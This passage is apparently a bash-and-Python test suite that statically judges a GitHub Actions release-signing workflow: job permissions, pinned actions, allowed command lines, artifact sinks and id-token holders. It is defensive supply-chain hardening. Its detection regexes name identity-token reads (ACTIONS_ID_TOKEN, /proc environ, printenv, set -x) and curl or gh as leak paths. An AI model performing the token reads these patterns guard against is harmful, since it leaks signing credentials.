#!/usr/bin/env bash
# proves: REQ-CHAIN-001-AC1, REQ-CHAIN-001-AC2, REQ-CHAIN-001-AC3, REQ-CHAIN-001-AC7, REQ-CHAIN-002-AC4, REQ-CHAIN-003-AC5, REQ-CHAIN-007-AC18
# proves: REQ-CHAIN-004-AC10, REQ-CHAIN-005-AC4 — the Sign job and its signing of the Build and Rebuild records; wording pending the owner's approval where the one-key change makes the approved sentence false
# proves: REQ-CHAIN-001-AC9
# Static half of the Sign boundary: four judges (judge_sign: the steps of the sign jobs; judge_build: the signing
# steps of the build jobs; judge_tree: the tracked files of the repository; judge_calls: who may call release.yml
# and which of its jobs carry the guard), each first shown to pass a known-good fixture and to fail every mutated
# copy, then applied to the real tree.
# sign-check also signs the release files on every tag run (cache#912): after Check's records it runs bin/release-signatures.sh over Build's
# verified outputs, which it downloads, and uploads release-signed/ as the artifact release-signed; no step of the sign jobs carries an if.
# The signer table is bin/chain-test-signers.json, shared with chain-records-test.sh. Needs python3 with
# PyYAML.
set -euo pipefail
# the red cases of this suite are the ones listed in test-evidence/known-red.json: the run passes only when they are EXACTLY the red cases (bin/chain-known-red.py)
if [ -z "${CHAIN_KNOWN_RED_INNER:-}" ]; then
  _rc=0; _out=$(CHAIN_KNOWN_RED_INNER=1 CHAIN_FINDINGS=1 bash "$0" "$@" 2>&1) || _rc=$?
  printf '%s\n' "$_out"
  printf '%s\n' "$_out" | python3 "$(cd "$(dirname "$0")" && pwd)/chain-known-red.py" judge --suite bin/chain-sign-wiring-test.sh --inner-rc "$_rc"
  exit $?
fi
root=$(cd "$(dirname "$0")/.." && pwd)
work=$(mktemp -d); trap 'rm -rf "$work"' EXIT
FXDIR="$work/fx"; mkdir -p "$FXDIR"   # fixture strings that name a download tool are written here by quoted here-documents (pin-age proves them as text)
# the sinks the judge calls an artifact (a pattern that names a download tool): written as text, read into the judge's environment
cat > "$FXDIR/sink_artifact_rx" <<'FXEOF'
upload|curl|\bgh\b
FXEOF
SINK_ARTIFACT_RX=$(cat "$FXDIR/sink_artifact_rx")
export SINK_ARTIFACT_RX
pass=0 failn=0
python3 -c 'import yaml' 2> /dev/null || { echo "FAIL python3 needs PyYAML (install the python3-yaml package)"; exit 1; }
cat > "$work/judge.py" <<'PY'
import glob, json, os, re, sys, yaml
SHA = r"[0-9a-f]{40}"
TOKEN = r"ACTIONS_ID_TOKEN|ACTIONS_RUNTIME|id-token|getIDToken|oidc|/proc/\S*environ|\bprintenv\b|\benv\b\s*(\||>|$)|\bset\s+-\w*x"

sys.path.insert(0, os.path.join(os.environ["CHAIN_ROOT"], "bin"))
import importlib.util
_spec = importlib.util.spec_from_file_location("chain_test_signers", os.path.join(os.environ["CHAIN_ROOT"], "bin/chain-test-signers.py"))
_cts = importlib.util.module_from_spec(_spec); _spec.loader.exec_module(_cts)
TABLE = _cts.load_table()
strip, logical = _cts.strip, _cts.logical
yload = _cts.yload                       # the ONE duplicate-refusing loader, shared with the hostile judge
def load(path):
    return yload(open(path).read()), open(path).read()
def signer_calls(text, strip_comments=True): return _cts.signer_calls(text, TABLE, strip_comments)

R_PRINTF = r"printf '%s' \"\$DIGESTS\" > digests\.json"
R_PRINTF_REC = r"printf '%s' \"\$RECORDS\" > rebuild-records\.json"
R_INSTALL_AWS = r"bash bin/install-scanner\.sh aws-cli"      # KA-2 p4 group 4: the pinned aws CLI, installed in the three jobs that reach KMS
R_SIGNSTAGED = r"bash bin/witness-sign-staged\.sh staged signed"
R_SIGNSTAGED_RUNNER = r"bash bin/witness-sign-staged\.sh staged/(ubuntu-24\.04|ubuntu-24\.04-arm) signed/(ubuntu-24\.04|ubuntu-24\.04-arm)"      # Check: one tree per runner, each signed on its own
R_INSTALL_WIT = r"bash bin/install-scanner\.sh witness"
R_SIGNATURES = r"bash bin/release-signatures\.sh"      # sign-check's release signing step
# the Witness records of the building jobs carry a throwaway key's signature only (owner Oct 22, ops/docs/ratify/2026-10-22-witness-signed-outside-build.md): Sign checks them against
# the artifacts it receives and signs each one keyless; the Rebuild records in their own job, which receives no Rebuild apk or image (the owner's separation rule)
R_REC_BUILD = r"env -u ACTIONS_ID_TOKEN_REQUEST_TOKEN -u ACTIONS_ID_TOKEN_REQUEST_URL python3 -I -B bin/chain-verify\.py sign-records --stage build --template \.github/policy/release-policy\.template\.json --digests digests\.json --artifacts-dir artifacts --out staged --record-dir witness-build --record-dir witness-apk-ubuntu-24\.04 --record-dir witness-apk-ubuntu-24\.04-arm"
R_REC_REBUILD = r"env -u ACTIONS_ID_TOKEN_REQUEST_TOKEN -u ACTIONS_ID_TOKEN_REQUEST_URL python3 -I -B bin/chain-verify\.py sign-records --stage rebuild --template \.github/policy/release-policy\.template\.json --digests digests\.json --expect-digests rebuild-records\.json --out staged --record-dir witness-rapk-ubuntu-24\.04 --record-dir witness-rapk-ubuntu-24\.04-arm --record-dir witness-rebuild"
R_REC_CHECK = r"env -u ACTIONS_ID_TOKEN_REQUEST_TOKEN -u ACTIONS_ID_TOKEN_REQUEST_URL python3 -I -B bin/chain-verify\.py sign-records --stage check --template \.github/policy/release-policy\.template\.json --digests digests\.json --expect-digests rec-digests/ubuntu-24\.04/check-records\.json --expect-digests rec-digests/ubuntu-24\.04-arm/check-records\.json --artifacts-dir artifacts --out staged" + "".join(" --record-dir rec-check/%s/witness-%s" % (r, n) for r in ("ubuntu-24\\.04", "ubuntu-24\\.04-arm") for n in ("scanners", "acceptance", "runtime"))
RUNNERS = ("ubuntu-24.04", "ubuntu-24.04-arm")
EXPECT_STEPS = {
    "sign": [("checkout",), ("download", "witness-build", "witness-build")]
            + [("download", n, "witness-build") for n in ("digests", "items")]
            + [("download", "witness-apk-" + r, "witness-apk-" + r) for r in RUNNERS]
            + [("download", "images", "artifacts/witness-build/out"), ("download", "dist", "artifacts/witness-build/dist")]
            + [("download", "apk-" + r, "artifacts/witness-apk-" + r + "/out") for r in RUNNERS]
            + [("install", "aws-cli"), ("printf",), ("records", "build"), ("signstaged",), ("sign",), ("upload", "provenance", "provenance"),
               ("upload", "signed-witness-build", "signed/witness-build")]
            # ROW 2: Build's signed apk records leave Sign too, each as its own artifact (apk-compare --build-apk reads them in Release)
            + [("upload", "signed-witness-apk-" + r, "signed/witness-apk-" + r) for r in RUNNERS],
    "sign-rebuild": [("checkout",)]
            + [("download", "witness-rapk-" + r, "witness-rapk-" + r) for r in RUNNERS]
            + [("download", "witness-rebuild", "witness-rebuild"), ("install", "aws-cli"), ("printf",), ("printfrec",), ("records", "rebuild"), ("signstaged",)]
            + [("upload", "signed-witness-rapk-" + r, "signed/witness-rapk-" + r) for r in RUNNERS]
            + [("upload", "signed-witness-rebuild", "signed/witness-rebuild")],
    # REQ-REL-011-AC1 (cache#606): the third call signs the Check jobs' records; Sign receives the records and the check-results the records name, nothing else
    "sign-check": [("checkout",)]
            + [("download", "witness-check-" + r, "rec-check/" + r) for r in RUNNERS]
            + [("download", "check-results-" + r, "artifacts/check-results-" + r) for r in RUNNERS]
            + [("download", "check-records-" + r, "rec-digests/" + r) for r in RUNNERS]
            + [("download", n, "witness-build") for n in ("digests", "items")]
            + [("download", "images", "images"), ("download", "dist", "dist")]
            + [("download", "apk-" + r, "apks/" + r) for r in RUNNERS]
            + [("download", "check-results-ubuntu-24.04", "check-results/ubuntu-24.04")]
            + [("install", "aws-cli"), ("printf",), ("records", "check")]
            + [("signstaged", r) for r in RUNNERS] + [("signatures",)]
            + [("upload", "signed-witness-check-" + r, "signed/" + r) for r in RUNNERS] + [("upload", "release-signed", "release-signed")],
}
R_SIGN = r"bash bin/with-aws-token\.sh sign --check --digests digests\.json --items witness-build/items\.json --build-record signed/witness-build/build-collection\.json --template \.github/policy/release-policy\.template\.json --out provenance"
SIGN_ROLE = "arn:aws:iam::821302803867:role/fosterstack-cache-release-signing"      # the role of the release Sign identity (ops/terraform/aws-apply/main.tf :382, README :62)
def want_sign_env():
    m = re.search(r'^RELEASE_KEY_REF = "([^"]+)"$', open(os.path.join(os.environ["CHAIN_ROOT"], "bin/chain-verify.py")).read(), re.M)
    return {"AWS_ROLE_ARN": SIGN_ROLE, "AWS_REGION": "us-east-1", "RELEASE_KMS_KEY_REF": m.group(1) if m else "<RELEASE_KEY_REF not found>"}
def judge_sign(path):
    if not os.path.exists(path): return ["missing: " + path]
    try: d, text = load(path)
    except Exception as ex: return ["AC1: %s cannot be judged (%s: %s)" % (os.path.basename(path), type(ex).__name__, ex)]
    bad = []
    try: allowed = set(json.load(open(os.environ.get("CHAIN_ALLOWED") or os.path.join(os.environ.get("CHAIN_ROOT", "."), ".github/policy/allowed-actions.json"))).get("actions", []))
    except (OSError, ValueError): allowed = None; bad.append("AC2: the allowed-actions list is unreadable (fail closed)")
    extra_top = set(d) - {"name", "on", "permissions", "jobs"}
    if extra_top: bad.append("AC3: top-level keys %s are not allowed (defaults.run.shell, concurrency, run-name, env can reroute every run step)" % sorted(extra_top))
    on = d.get("on")
    if not isinstance(on, dict) or set(on) != {"workflow_call"}:
        bad.append("AC1: on: must be exactly workflow_call: %s" % on)
    call = (on or {}).get("workflow_call") or {} if isinstance(on, dict) else {}
    inputs = call.get("inputs") or {}
    if set(inputs) != {"digests", "stage", "records"} or any((inputs.get(k) or {}).get("type") != "string" for k in ("digests", "stage", "records")):
        bad.append("AC2: the only inputs must be `digests`, `stage` and `records` (all string; records is the Rebuild record digests for the rebuild call: Check's lists come as artifacts), found %s" % sorted(inputs))
    if call.get("secrets"): bad.append("AC3: the workflow declares secrets")
    if call.get("outputs"): bad.append("AC3 (step output sink): workflow_call outputs are not allowed")
    if d.get("env"): bad.append("AC3: workflow-level env is not allowed")
    if re.search(r"secrets\b|toJSON|\bcontext\b", text): bad.append("AC3/002-AC4: secrets, toJSON or context appear in the file")
    jobs = d.get("jobs") or {}
    if set(jobs) != {"sign", "sign-rebuild", "sign-check"}: bad.append("AC1: exactly the jobs sign, sign-rebuild and sign-check are required, found %s" % sorted(jobs))
    for name, j in jobs.items():
        ro = j.get("runs-on")
        if not isinstance(ro, str) or not _cts.HOSTED.fullmatch(ro):   # the ONE closed runner set, shared with the stage grammar (Sonnet r7 R2)
            bad.append("AC1: job %s must run on a GitHub-hosted ubuntu runner, got %r" % (name, ro))
        for k in ("container", "services", "uses", "env", "outputs", "strategy", "needs", "environment", "defaults", "secrets"):
            if k in j: bad.append("AC2/AC3: job %s has `%s`, which Sign's job must not have" % (name, k))
        stg = {"sign": "build", "sign-rebuild": "rebuild", "sign-check": "check"}.get(name, "?")
        if j.get("if") != "${{ inputs.stage == '%s' }}" % stg:
            bad.append("AC1: job %s must have exactly `if: ${{ inputs.stage == '%s' }}` (the release graph calls this file once per stage), found %r" % (name, stg, j.get("if")))
        perm = j.get("permissions")
        if not isinstance(perm, dict) or perm.get("id-token") != "write" or any(v == "write" for k, v in perm.items() if k != "id-token"):
            bad.append("AC3: Sign's permissions must be id-token: write and no other write: %s" % perm)
        seq = []
        for s in j.get("steps") or []:
            sn = s.get("name") or s.get("uses") or s.get("run")
            extra = set(s) - {"name", "uses", "with", "run", "env", "id", "if"}
            if extra: bad.append("AC2: step %r has %s" % (sn, sorted(extra)))
            u, w, run, env = s.get("uses"), s.get("with") or {}, s.get("run"), s.get("env") or {}
            if (u is None) == (run is None): bad.append("AC2: step %r must have exactly one of uses/run" % sn); continue
            if u is not None and env: bad.append("AC3: step %r passes env to an action" % sn)
            if u is not None:
                m = re.fullmatch(r"(actions/[a-z-]+)@(%s)( #.*)?" % SHA, u)
                if not m: bad.append("AC2: step %r uses %r; only a pinned actions/checkout, download-artifact or upload-artifact" % (sn, u)); continue
                act = m.group(1)
                if allowed is not None and u.split(" #")[0] not in allowed: bad.append("AC2: step %r uses %s, which is not on the allowed-actions list" % (sn, u.split(" #")[0]))
                if act == "actions/checkout":
                    seq.append(("checkout",))
                    if set(w) - {"persist-credentials", "fetch-depth"} or w.get("persist-credentials") != "false":
                        bad.append("AC3: checkout must say persist-credentials: false explicitly (the default writes the job token into .git/config): %s" % w)
                elif act == "actions/download-artifact":
                    seq.append(("download", w.get("name"), w.get("path")))
                    if set(w) - {"name", "path"} or ("download", w.get("name"), w.get("path")) not in EXPECT_STEPS.get(name, []):
                        bad.append("AC2: step %r downloads %s; Sign downloads only the records and the artifacts it signs, at the fixed paths (data, never run); sign-check also takes Build's verified outputs for bin/release-signatures.sh, each at its fixed path; sign-rebuild receives no Rebuild apk or image" % (sn, w))
                elif act == "actions/upload-artifact":
                    seq.append(("upload", w.get("name"), w.get("path")))
                    if ("upload", w.get("name"), w.get("path")) not in EXPECT_STEPS.get(name, []) or set(w) - {"name", "path", "if-no-files-found", "retention-days"}:
                        bad.append("AC3 (artifact sink): step %r uploads %s; only provenance, the signed-witness-* directories and release-signed (sign-check's release files) may leave Sign" % (sn, w))
                else:
                    bad.append("AC2: step %r uses %s, which Sign may not" % (sn, act))
            else:
                if not isinstance(run, str) or "\\\n" in run or re.search(r"[^\x20-\x7e\n]", run):
                    bad.append("AC1 run line: step %r has a backslash-newline or a control, non-ASCII or invisible character (str.strip() and bash would read different words)" % sn); continue
                line = run.strip()
                if "\n" not in line and re.fullmatch(R_PRINTF, line):
                    seq.append(("printf",))
                    if env != {"DIGESTS": "${{ inputs.digests }}"}: bad.append("AC3: the digests step must have exactly env DIGESTS: ${{ inputs.digests }}, found %s" % env)
                elif "\n" not in line and re.fullmatch(R_PRINTF_REC, line):
                    seq.append(("printfrec",))
                    if env != {"RECORDS": "${{ inputs.records }}"}: bad.append("AC3: the records step must have exactly env RECORDS: ${{ inputs.records }}, found %s" % env)
                elif "\n" not in line and re.fullmatch(R_INSTALL_AWS, line):
                    seq.append(("install", "aws-cli"))
                    if env: bad.append("AC3: step %r passes env" % sn)
                elif "\n" not in line and re.fullmatch(R_SIGN, line):
                    seq.append(("sign",))
                    if env != want_sign_env(): bad.append("W1: the provenance signing step must have exactly the step env %s (literals; the key reference is the verifier's RELEASE_KEY_REF), found %s" % (want_sign_env(), env))
                elif "\n" not in line and re.fullmatch(R_SIGNATURES, line):
                    seq.append(("signatures",))
                    if env != want_sign_env(): bad.append("S3: the release signing step must have exactly the step env %s (literals, as the other signing steps), found %s" % (want_sign_env(), env))
                elif "\n" not in line and re.fullmatch(R_SIGNSTAGED, line):
                    seq.append(("signstaged",))
                    if env != want_sign_env(): bad.append("W1: the staged-signing step must have exactly the step env %s (literals; the key reference is the verifier's RELEASE_KEY_REF), found %s" % (want_sign_env(), env))
                elif "\n" not in line and (m := re.fullmatch(R_SIGNSTAGED_RUNNER, line)) and m.group(1) == m.group(2):
                    seq.append(("signstaged", m.group(1)))
                    if env != want_sign_env(): bad.append("W1: the staged-signing step must have exactly the step env %s (literals; the key reference is the verifier's RELEASE_KEY_REF), found %s" % (want_sign_env(), env))
                elif "\n" not in line and (re.fullmatch(R_REC_BUILD, line) or re.fullmatch(R_REC_REBUILD, line) or re.fullmatch(R_REC_CHECK, line)):
                    kind = "build" if re.fullmatch(R_REC_BUILD, line) else "rebuild" if re.fullmatch(R_REC_REBUILD, line) else "check"
                    seq.append(("records", kind))
                    if env: bad.append("AC3: the records step passes env %s" % sorted(env))
                else:
                    sinks = [n for n, rx in (("file", r">>?\s*\S|\btee\b|\bcp\b|\bmv\b"), ("log", r"\becho\b|\bprintf\b|\bcat\b|\bset\s+-\w*x"),
                                             ("step output", r"GITHUB_(OUTPUT|ENV|STEP_SUMMARY|PATH)"), ("artifact", os.environ["SINK_ARTIFACT_RX"])) if re.search(rx, run)]
                    why = "touches the identity token request (sinks reachable: %s)" % (", ".join(sinks) or "none, but no step may touch it") if re.search(TOKEN, run, re.I) else "is not one of the allowed command lines (install witness or the aws CLI; printf an env value into one of the four record/digest files; the three sign-records forms; witness-sign-staged.sh; bin/release-signatures.sh in sign-check; the one chain-verify.py sign --check ... --out provenance)"
                    bad.append("AC2/AC3: run step %r %s" % (sn, why))
                if "${{" in run or ".." in run: bad.append("AC2: run step %r interpolates an expression or uses `..`" % sn)
            # S3: no step of sign, sign-rebuild or sign-check carries an if (the job-level guard S decides for the whole job)
            if "if" in s: bad.append("S3: step %r of %s carries an if; no step of the sign jobs may (the job-level guard S decides)" % (sn, name))
        want = EXPECT_STEPS.get(name)
        if want is not None and seq != want: bad.append("AC2: job %s's steps must be exactly %s in that order (check-then-sign: the records step and, in sign, the provenance step are the only signers), found %s" % (name, want, seq))
    return bad

SIGN_JOBS = ("sign", "sign-check")      # REQ-REL-017-AC11: sign-rebuild and sign-tag are gone; a provenance signer in any other job of release.yml is refused
# release runs no signing tool: its secrets and GH_TOKEN are governed by REQ-REL-011-AC3 and REQ-CHAIN-001, not judged here (the environment sign is still refused to them)
NOT_SIGNING_JOBS = ("release",)

def judge_build(path):
    if not os.path.exists(path): return []
    try: d, text = load(path)
    except Exception as ex: return ["AC1: %s cannot be judged (%s: %s)" % (os.path.basename(path), type(ex).__name__, ex)]
    bad = []
    wf_env = d.get("env") or {}
    for jn, j in (d.get("jobs") or {}).items():
        if jn in NOT_SIGNING_JOBS:   # exempt from the secret and token judgement only; the environment sign stays Sign's four jobs'
            if j.get("environment") == "sign": bad.append("002-AC4: job %s is not a Sign job and may not run in the environment sign" % jn)
            continue
        steps = j.get("steps") or []
        # bin/witnessed-local.sh is Build's signer: it signs each building step's record with a throwaway key
        signs = [s for s in steps
                 if signer_calls(yaml.dump(s, width=10**6)) or "bin/witnessed-local.sh" in str(s.get("run"))]
        if not signs: continue
        job_blob = yaml.dump([j.get("env") or {}, j.get("secrets") or {}, wf_env], width=10**6)
        sign_job = jn in SIGN_JOBS and j.get("environment") == "sign"      # Sign's four jobs run in the environment sign (REQ-CHAIN-001-AC9); no other job that signs has an environment
        if re.search(r"secrets\.|secrets\[|github\.token|toJSON|secrets\b", job_blob) or (j.get("environment") and not sign_job) or j.get("secrets"):
            bad.append("002-AC4: job %s has signing steps and job/workflow-level env, secrets or an environment that can hand a secret to them" % jn)
        for s in steps:
            if re.search(r"GITHUB_ENV", str(s.get("run") or "")) and re.search(r"secrets\.|github\.token|toJSON|ACTIONS_ID_TOKEN|\$\{\{", str(s.get("run") or "") + yaml.dump(s.get("env") or {}, width=10**6)):
                bad.append("002-AC4: job %s writes a secret or token into GITHUB_ENV in a job that signs" % jn)
        for s in signs:
            nm = s.get("name") or s.get("uses")
            env = dict(s.get("env") or {})
            blob = yaml.dump({**s, "env": env}, width=10**6)
            if re.search(r"secrets\.|secrets\[|github\.token|toJSON|secrets\b", blob) or "GH_TOKEN" in env:
                bad.append("002-AC4: signing step %r takes a secret or the job token" % nm)
            for fm in re.finditer(r"--(annotation|certificate-[a-z-]+|oidc-[a-z-]+|fulcio-oidc-client-id|signer-fulcio-[a-z-]+)[ =]+\S*\$\{\{", blob):
                bad.append("002-AC4: signing step %r puts an expression into %s" % (nm, fm.group(1)))
    return bad

# BUILD CONFIGURATION outside bin/ and .github/ that the build tooling reads (the file allowlist's config files): each one listed
BUILD_CONFIG_GLOBS = (".gitignore", ".golangci.yml", ".grype.yaml", ".ko.yaml", ".githooks/*")
def build_config(base, bad):
    """Every build configuration file is listed in .github/policy/build-config-files.json; a missing or unlisted
    one is a finding (rule 61: goreleaser and the Dockerfiles are removed, so there is no file whose keys need a closed set)."""
    p = os.path.join(base, ".github/policy/build-config-files.json")
    try: listed = {r["path"] for r in (_cts.jload(p)["files"] if os.path.exists(p) else [])}
    except Exception as ex: bad.append("AC1: build-config-files.json is malformed (%s)" % ex); return
    present = sorted({os.path.relpath(f, base) for g in BUILD_CONFIG_GLOBS for f in glob.glob(os.path.join(base, g)) if os.path.isfile(f)})
    for x in present:
        if x not in listed: bad.append("AC1: build config file not listed: %s: add it to build-config-files.json" % x)
    for x in sorted(listed - set(present)): bad.append("AC1: build config file missing: %s: update build-config-files.json" % x)

COMPILED = (".pyc", ".pyo", ".so", ".pyd", ".dll")

def compiled_code(base, bad):
    """No __pycache__ directory and no compiled or native code file (.pyc .pyo .so .pyd .dll) anywhere under bin/ or .github/ (Opus #249
    r5): Python would run it instead of, or beside, the hashed source."""
    for top in ("bin", ".github"):
        for dp, dirs, fs in os.walk(os.path.join(base, top)):
            for x in sorted(dirs):
                if x.lower() == "__pycache__": bad.append("AC1: %s is a bytecode cache directory (only hashed source may run)" % os.path.relpath(os.path.join(dp, x), base))
            for x in sorted(fs):
                if x.lower().endswith(COMPILED): bad.append("AC1: %s is compiled or native code (only hashed source may run)" % os.path.relpath(os.path.join(dp, x), base))

def stdlib_shadows(base, bad):
    """No file or directory under bin/ or .github/ is named after a standard-library module (Opus #249 r4): Python puts a script's own
    directory first on sys.path, so bin/json.py, bin/hashlib.pyc, bin/__pycache__/argparse.*.pyc or a bin/base64/ package would replace
    that module for any script run from there without -I. The Sign job runs isolated (python3 -I); this is the second belt."""
    names = set(sys.stdlib_module_names)
    for top in ("bin", ".github"):
        for dp, dirs, fs in os.walk(os.path.join(base, top)):
            for x in sorted(dirs):
                if x.lower() in names: bad.append("AC1: %s is a directory named after the standard-library module %s" % (os.path.relpath(os.path.join(dp, x), base), x))
            for x in sorted(fs):
                stem = x.split(".")[0].lower()
                if x.lower().endswith((".py", ".pyc")) and stem in names:
                    bad.append("AC1: %s is named after the standard-library module %s (it would shadow it)" % (os.path.relpath(os.path.join(dp, x), base), stem))

MERGE_TAG = "tag:yaml.org,2002:merge"

def merge_keys(base, files, bad):
    """No YAML merge key anywhere in any workflow or composite action (Opus #249 r5; one structural rule for an open class): a `<<` key or a
    node tagged !!merge, at any depth, would supply keys that a reader which does not merge (BaseLoader) never sees."""
    for f in signing_files(base):
        try: root = yaml.compose(open(f).read(), Loader=yaml.BaseLoader)
        except Exception as ex:             # fail closed: a file that cannot be read as ONE YAML document cannot be judged
            bad.append("AC1: %s does not parse as one YAML document (%s)" % (os.path.relpath(f, base), type(ex).__name__)); continue
        todo, seen = [(root, "")], set()
        while todo:
            n, path = todo.pop()
            if n is None or id(n) in seen: continue      # each node once: an alias bomb shares nodes and must not explode the walk
            seen.add(id(n))
            if n.tag == MERGE_TAG: bad.append("AC1: %s%s uses a merge key (!!merge); write it out in full" % (os.path.relpath(f, base), path))
            if isinstance(n, yaml.MappingNode):
                keys = set()
                for k, v in n.value:
                    kv = k.value if isinstance(k, yaml.ScalarNode) else "?"
                    if not isinstance(k, yaml.ScalarNode): bad.append("AC1: %s%s has a mapping key that is not a plain scalar" % (os.path.relpath(f, base), path))
                    elif kv.strip().casefold() in keys: bad.append("AC1: %s%s repeats the key %r (a YAML reader keeps only one of them)" % (os.path.relpath(f, base), path, kv))
                    else: keys.add(kv.strip().casefold())
                    if isinstance(k, yaml.ScalarNode) and k.value.strip() == "<<": bad.append("AC1: %s%s uses a merge key (<<); write it out in full" % (os.path.relpath(f, base), path))
                    todo += [(k, path + "/" + kv), (v, path + "/" + kv)]
            elif isinstance(n, yaml.SequenceNode):
                todo += [(x, "%s/%d" % (path, i)) for i, x in enumerate(n.value)]

def id_token_jobs(base, files, bad):
    """A job may hold id-token: write (its own permissions, or the workflow's when it sets none; write-all counts) only if
    .github/policy/id-token-jobs.json lists (workflow, job) with a reason; a listed pair that does not hold it is stale. Keyless signing needs
    the job's OIDC token, so this closes signers the text scans cannot see: remote reusable workflows, in-process libraries, files outside
    bin/ and .github/, tools missing from the signer table."""
    p = os.path.join(base, ".github/policy/id-token-jobs.json")
    try: rows = _cts.jload(p)["jobs"] if os.path.exists(p) else []
    except Exception as ex: bad.append("AC1: id-token-jobs.json is malformed (%s)" % ex); return
    listed = set()
    for r in rows:
        if not str(r.get("reason") or "").strip(): bad.append("AC1: id-token-jobs.json row without a reason: %s" % r)
        listed.add((r.get("workflow"), r.get("job")))
    def holds(perm):                    # case-insensitive (Sonnet r5): Write and Write-All count as holding the token here
        if isinstance(perm, str): return perm.strip().lower() == "write-all"
        return isinstance(perm, dict) and any(str(k).strip().lower() == "id-token" and str(v).strip().lower() == "write" for k, v in perm.items())
    held = set()
    for f in files:
        try: d = yload(open(f).read()) or {}
        except Exception as ex:
            bad.append("AC1: %s does not parse, so its id-token holders cannot be checked (%s)" % (os.path.basename(f), type(ex).__name__)); continue
        wf = os.path.basename(f)
        if not isinstance(d, dict) or not isinstance(d.get("jobs", {}), dict):
            bad.append("AC1: %s is not a workflow mapping with a jobs mapping, so its id-token holders cannot be checked" % wf); continue
        for jn, j in (d.get("jobs") or {}).items():
            if isinstance(j, dict) and holds(j["permissions"] if "permissions" in j else d.get("permissions")):
                held.add((os.path.basename(f), jn))
    for wf, jn in sorted(held - listed): bad.append("AC1: %s job %s holds id-token: write but is not listed in id-token-jobs.json" % (wf, jn))
    for wf, jn in sorted(listed - held): bad.append("AC1: id-token-jobs.json lists %s job %s, which does not hold id-token: write (stale)" % (wf, jn))

action_files, signing_files = _cts.action_files, _cts.signing_files   # ONE discovery routine, shared with the records judge (B8)

V022_WORKFLOWS = set("""acceptance.yml agent-review-gate.yml auditor.yml ci.yml codeql.yml
go-freshness.yml main-candidate-rescan.yml release.yml reserved-branch-guard.yml scan.yml scorecard.yml
stage-acceptance-artifacts.yml stage-promote.yml stage-acceptance-k8s.yml stage-acceptance-predicate.yml
stage-admission.yml stage-authorize.yml stage-build.yml stage-image.yml stage-promote.yml stage-reproducibility.yml
stage-verify.yml supply-chain.yml""".split())

def only_new_workflow(files, bad):
    """001-AC1: release.yml (it existed at v0.2.2) is the only signing workflow file v0.3.0 has: the files added beyond v0.2.2 are persona-uat.yml, the persona proof's own file, and full-suite.yml, the full suite at promotion (docs/ratify/2026-11-10-full-suite-at-promotion.md:11-12). No stage-*.yml file is added."""
    # promote.yml (v0.4 piece 6) is allowed beside them: it signs nothing, and the sign-job checks below still bind every file
    new = sorted(os.path.basename(f) for f in files if os.path.basename(f) not in V022_WORKFLOWS | {"promote.yml", "wolfi-refresh.yml"})   # wolfi-refresh.yml: the daily refresh that left go-freshness.yml; it is no part of the release chain
    if set(new) != {"persona-uat.yml", "full-suite.yml"}:
        bad.append("AC1: workflow files added since v0.2.2 must be persona-uat.yml and full-suite.yml (docs/ratify/2026-11-10-full-suite-at-promotion.md:11-12), found %s" % new)

def listed_signers(base, bad):
    """001-AC1: "every other signing call being listed with its reason in .github/policy/chain-signers.json" (never a provenance signer)."""
    allowed, sf = {}, os.path.join(base, ".github/policy/chain-signers.json")
    if not os.path.exists(sf): bad.append("AC1: missing .github/policy/chain-signers.json (the signing calls other than Sign's provenance, each with a reason)"); return allowed
    try: srows = _cts.jload(sf).get("signers") or []
    except Exception as ex: bad.append("AC1: chain-signers.json is malformed (%s)" % ex); return allowed
    for r in srows:
        if not str(r.get("reason") or "").strip(): bad.append("AC1: signer row without a reason: %s" % r)
        if any(e["prov"] == "always" for e in TABLE if re.search(e["regex"], str(r.get("tool", "")))): bad.append("AC1: signer list names a provenance signer: %s" % r)
        allowed.setdefault(r.get("file"), set()).add(r.get("tool"))
    return allowed

def decoded_text(d):
    """The step text GitHub runs, as YAML DECODES it (Sonnet #249 r7 R1): for every step of every job (jobs.*.steps) or of a composite
    action (runs.steps), its uses: and its run: on a step line, then each with: value, in the step-line shape the signer table's step
    context expects. Folded and plain multi-line scalars, escapes (\\t, \\x63, \\u0063, an escaped line break), tags and flow forms
    are all resolved by the parser, so the scan sees the command the runner sees."""
    steps = []
    if isinstance(d, dict):
        for j in (d.get("jobs") or {}).values() if isinstance(d.get("jobs"), dict) else []:
            if isinstance(j, dict):
                if isinstance(j.get("uses"), str): steps.append({"uses": j["uses"], "with": j.get("with")})
                steps += [x for x in (j.get("steps") or []) if isinstance(x, dict)] if isinstance(j.get("steps"), list) else []
        runs = d.get("runs")
        if isinstance(runs, dict) and isinstance(runs.get("steps"), list): steps += [x for x in runs["steps"] if isinstance(x, dict)]
    out = []
    for st in steps:
        if isinstance(st.get("uses"), str): out.append("- uses: " + st["uses"])
        if isinstance(st.get("run"), str): out.append("- run: " + st["run"])
        w = st.get("with")
        for k, v in (w.items() if isinstance(w, dict) else []):
            out.append("  %s: %s" % (k, v if isinstance(v, str) else json.dumps(v)))
    return "\n".join(out) + "\n"

def decoded_signer_calls(f, rel, bad):
    """signer_calls over the decoded step text; a file that does not parse (with the duplicate-refusing loader) is a finding."""
    try: d = yload(open(f).read())
    except Exception as ex:
        bad.append("AC1: %s does not parse, so its decoded steps cannot be scanned for signers (%s)" % (rel, type(ex).__name__)); return []
    return signer_calls(decoded_text(d))

def release_calls(f, rel, bad):
    """The signer calls of release.yml with the provenance ones of Sign's four jobs left out: those jobs may sign, no other job of the file may (the text of the file is scanned
    with the four jobs cut out, then each job as the runner decodes it)."""
    text = open(f).read()
    try: jobs = (yload(text) or {}).get("jobs") or {}
    except Exception as ex:
        bad.append("AC1: %s does not parse, so its decoded steps cannot be scanned for signers (%s)" % (rel, type(ex).__name__)); return []
    for jn in SIGN_JOBS:
        text = re.sub(r"\n  " + re.escape(jn) + r":\n(?:(?!  \S).*\n)*", "\n", text)
    calls = signer_calls(text)
    for jn, job in jobs.items():
        for c in signer_calls(decoded_text({"jobs": {jn: job}})):
            if jn not in SIGN_JOBS or not c[1]: calls.append(c)
    return calls

def direct_signers(base, files, allowed, bad):
    """001-AC1: "no other workflow, composite action ... signs provenance" (each workflow and composite action matched by the signer table)."""
    wfdir = os.path.join(base, ".github/workflows")
    disc = []
    found = signing_files(base, disc)          # workflows, composite actions and any other jobs:/runs: YAML anywhere (Codex #249 r7 B8, r8 B4)
    bad += ["AC1: " + x for x in disc]
    called, judged = set(), set()
    for f in found:
        rel = os.path.relpath(f, wfdir) if f in files else os.path.relpath(f, base)
        judged.add(rel)
        for e, pv, line in (release_calls(f, rel, bad) if rel == "release.yml" else signer_calls(open(f).read()) + decoded_signer_calls(f, rel, bad)):
